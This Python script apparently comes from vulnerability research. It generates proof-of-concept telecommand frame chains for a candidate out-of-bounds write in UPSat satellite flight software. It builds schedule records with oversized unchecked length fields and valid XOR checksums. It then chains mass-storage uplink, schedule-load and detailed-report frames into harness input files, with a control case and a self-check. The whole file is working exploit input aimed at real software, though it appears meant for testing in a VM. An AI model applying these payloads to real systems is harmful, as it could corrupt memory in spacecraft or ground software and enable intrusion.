#!/usr/bin/env python
# encoding: utf-8
# ------------------------------------------------------------------
# @FileName     : build_poc.py
# @Author       : zqy
# @Version:     : python3.13
# @Time         : 2026/12/22
# @Software     : VSCode
# @Description  : UPSat report_detailed 越界写候选 PoC 三帧输入生成器（待 VM 复现）
# @Details      :
#   【产物】对每个目标 tc_len 生成 <名字>.bin（三帧串联，直接重定向给
#     harness stdin）与同名 .hex（逐帧行模式备用，每帧一行 hex）。
#   【帧格式】实证自 adapter/stdio_upsat.py:27-47 build_ecss_frame：
#     10 字节头(0x18/node/seq BE/declared BE=py+5/0x10/type/sub/dest) +
#     payload + 0x00 + 全帧 XOR 尾；declared = payload+5，帧总长 = declared+7。
#   【记录布局】实证自 scheduling_service.c:619-691（96b75f2d 行号，原始口径
#     =652 处 cnv8_16LE len 无上界读）：[24-25] LE 为生效 len；[30..30+len)
#     为 inner tc 数据；[30+len]=verification_state；[31+len]=chk=XOR(前
#     30+len 字节) 且 chk!=0（:684）；report 匹配只看 [2]=app_id 与 [3]
#     =seq_count（:263-264），校验失败不影响匹配——本生成器仍给正确校验。
#   【自检】内置 len=32 先例记录重建断言（chk 必须= 0xC4，锚定 2026-12-17
#     positive_len32 实验 record_prefix/suffix），防偏移表回归。
#   【窗口】len=193 记录恰 225 字节=解析缓冲上界（load 侧零越界的干净窗
#     口上端）；len=180 为界内对照（若 PKT_NORMAL=198 则 11+180=191 在界
#     内，应不触发）；len=210 为"脏"上界（记录 242 字节>225，连带 load 侧
#     越界，用于观察两阶段复合行为）。PKT_NORMAL 数值在 VM pkt_pool.h，
#     未本地验证，阈值判读以 VM 实测为准。
#   【用法】python -B build_poc.py            # 在脚本目录生成 3 组 .bin/.hex
# ------------------------------------------------------------------
from pathlib import Path

NODE = 1          # --node 1（实验口径 OBC=1，枚举真值待 VM 核实）
DEST_ID = 6       # 实验先例 dest_id
SCHS_SID = 13     # MS sid：SCHS
FILLER = 0x42     # inner tc 数据填充字节
APID = 0x01       # 记录 [2] slot.app_id（帧三 apid 必须同值）
SEQCNT = 0xC0     # 记录 [3] slot.seq_count（帧三 seqcnt 必须同值）

SER_MS = 15       # mass storage service
SUB_MS_UPLINK = 14
SER_SCHS = 11
SUB_LOAD = 22     # SC_LOAD_SCHEDULES
SUB_REPORT_DETAILED = 16  # SCHS_REPORT_SCH_DETAILED


def xor(buf):
    c = 0
    for b in buf:
        c ^= b
    return c


def build_record(tc_len, ver_state=0xA5):
    """按 load_schedules 解析偏移表构造计划记录，长度 = 32+tc_len 字节。
    ver_state 为 verification_state 标记字节（不在 XOR 范围内，自由度安全；
    PoC 用 0xA5 作越界观测标记，先例自检传 0 保持逐字节一致）。"""
    r = bytearray(32 + tc_len)
    r[0:2] = tc_len.to_bytes(2, "little")   # len 首读（死写，:619）
    r[2] = APID                             # slot.app_id（:622，匹配键）
    r[3] = SEQCNT                           # slot.seq_count（:624，匹配键）
    r[4] = 0                                # enabled（:626；通过校验后 :686 强制 true）
    r[5] = 1                                # sub_schedule_id（先例锚定）
    r[6] = 1                                # num_of_sch_tc（先例锚定）
    r[7:9] = b"\x00" * 2                    # intrlck_set/ass_id
    r[9] = 1                                # assmnt_type（先例锚定）
    r[10] = 0                               # sch_evt=0：避开 cross_schedules
    r[11:19] = b"\x00" * 8                  # release_time/timeout 大端 0
    r[19] = APID                            # tc_pck.app_id（:645）
    r[20] = 1                               # tc_pck.type=TC（:647）
    r[21] = 3                               # seq_flags（:649；先例值 0x03，自检锚定）
    r[22:24] = b"\x00\x00"                  # tc_pck.seq_count LE（:651）
    r[24:26] = tc_len.to_bytes(2, "little")  # 生效 len LE（:653，无上界检查）
    r[26] = 0                               # ack
    r[27] = SER_MS                          # tc ser_type（先例 0x0F）
    r[28] = SUB_MS_UPLINK                   # tc ser_subtype（先例 0x0E）
    r[29] = DEST_ID                         # tc dest_id
    for i in range(tc_len):                 # inner tc 数据（:667-674 拷贝源）
        r[30 + i] = FILLER
    r[30 + tc_len] = ver_state              # verification_state（:675，不入 XOR）
    chk = xor(r[0:30 + tc_len])             # XOR 覆盖 [0,30+len)，:680
    if chk == 0:                            # :684 要求 chk != 0
        r[30] ^= 0x01                       # 翻一个载荷字节，chk 必非零
        chk = xor(r[0:30 + tc_len])
    r[31 + tc_len] = chk                    # 校验字节（:677/:684 比对）
    return bytes(r), chk


def build_frame(payload, ser_type, ser_subtype, sequence=0xC000):
    """与 adapter build_ecss_frame 同构（stdio_upsat.py:27-47 实证）。"""
    payload = bytes(payload)
    body = bytearray(10)
    body[0] = 0x18
    body[1] = NODE
    body[2:4] = sequence.to_bytes(2, "big")
    body[4:6] = (len(payload) + 5).to_bytes(2, "big")   # declared = py+5
    body[6] = 0x10
    body[7] = ser_type
    body[8] = ser_subtype
    body[9] = DEST_ID
    frame = body + payload + b"\x00"        # 0x00 垫字节
    return bytes(frame) + bytes([xor(frame)])           # 全帧 XOR 尾


def build_chain(tc_len):
    """三帧链：MS_UPLINK 上传记录 → LOAD_SCHEDULES → REPORT_SCH_DETAILED。"""
    f1, f2, record, chk = build_upload_load(tc_len)
    f3 = build_frame(bytes([APID, SEQCNT]), SER_SCHS, SUB_REPORT_DETAILED)
    return f1, f2, f3, record, chk


def build_upload_load(tc_len):
    """两帧链：MS_UPLINK 上传记录 → LOAD_SCHEDULES（不含报告帧，
    用于隔离 mass_storage_schedule_load_api 的 f_read 写越界）。"""
    record, chk = build_record(tc_len)
    f1 = build_frame(bytes([SCHS_SID, 0x00, 0x00]) + record,
                     SER_MS, SUB_MS_UPLINK)
    f2 = build_frame(bytes([SCHS_SID]), SER_SCHS, SUB_LOAD)
    return f1, f2, record, chk


def self_check_precedent():
    """len=32 先例自检：重建 2026-12-17 positive_len32 记录并断言 chk=0xC4。"""
    prefix = bytes.fromhex("200001c00001010000010000000000000000000101030000")
    suffix_body = bytearray.fromhex(
        "000f0e06" + "42" * 32 + "00")      # [26..62]：头 + 0x42×32 + ver
    ref = prefix + (32).to_bytes(2, "little") + bytes(suffix_body)
    assert len(ref) == 63, len(ref)          # [0..62]，校验字节未含
    chk = xor(ref)
    assert chk == 0xC4, f"先例校验复算失败: {chk:#04x} != 0xC4"
    # 与本生成器同参重建（先例 verification_state=0），须逐字节一致
    mine, mychk = build_record(32, ver_state=0)
    assert mychk == 0xC4, f"生成器 len=32 chk={mychk:#04x} != 0xC4"
    assert mine == ref + bytes([0xC4]), "生成器记录与先例字节不一致"
    return True


def main():
    self_check_precedent()
    out_dir = Path(__file__).resolve().parent
    cases = [
        (180, "control_len180"),            # 界内对照（三帧）
        (193, "report_detailed_oob_len193"),  # 干净窗口上端（记录=225）
        (210, "report_detailed_oob_len210"),  # 脏上界（记录=242>225）
    ]
    for tc_len, name in cases:
        f1, f2, f3, record, chk = build_chain(tc_len)
        blob = f1 + f2 + f3
        (out_dir / f"{name}.bin").write_bytes(blob)
        hex_lines = "\n".join(f.hex() for f in (f1, f2, f3))
        (out_dir / f"{name}.hex").write_text(hex_lines + "\n",
                                             encoding="ascii")
        print(f"[{name}] tc_len={tc_len} 记录={len(record)}B chk={chk:#04x} "
              f"帧1={len(f1)}B(decl={len(f1)-7}) 帧2={len(f2)}B "
              f"帧3={len(f3)}B 总={len(blob)}B")
    # 两帧链（仅上传+装载）：隔离 mass_storage_schedule_load_api 的 f_read 写越界
    for tc_len, name in [(210, "load_buffer_overflow_len210")]:
        f1, f2, record, chk = build_upload_load(tc_len)
        blob = f1 + f2
        (out_dir / f"{name}.bin").write_bytes(blob)
        hex_lines = "\n".join(f.hex() for f in (f1, f2))
        (out_dir / f"{name}.hex").write_text(hex_lines + "\n",
                                             encoding="ascii")
        print(f"[{name}] tc_len={tc_len} 记录={len(record)}B chk={chk:#04x} "
              f"帧1={len(f1)}B(decl={len(f1)-7}) 帧2={len(f2)}B 总={len(blob)}B")
    print("自检：len=32 先例记录重建断言通过（chk=0xC4）")


if __name__ == "__main__":
    main()
